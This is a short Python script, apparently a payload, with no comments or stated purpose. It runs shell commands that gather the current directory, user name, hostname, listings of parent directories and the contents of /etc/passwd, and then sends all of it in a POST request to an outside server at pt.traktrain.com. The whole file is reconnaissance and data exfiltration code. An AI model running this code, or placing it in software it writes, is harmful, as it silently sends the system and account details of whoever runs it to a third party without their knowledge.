import urllib.request
import urllib.parse
import os

stream = os.popen('pwd')
pwd = stream.read()

stream2 = os.popen('whoami')
who = stream2.read()

stream3 = os.popen('hostname')
h = stream3.read()

stream4 = os.popen('ls -la ../')
ls = stream4.read()

stream5 = os.popen('ls -la ../../')
ls2 = stream5.read()

stream6 = os.popen('cat /etc/passwd')
ps = stream6.read()

params = urllib.parse.urlencode({'pwd': pwd, 'who': who, 'host': h, 'ls': ls, 'ls2': ls2, 'ps': ps}).encode()

urllib.request.urlopen("http://pt.traktrain.com/req.php", data=params);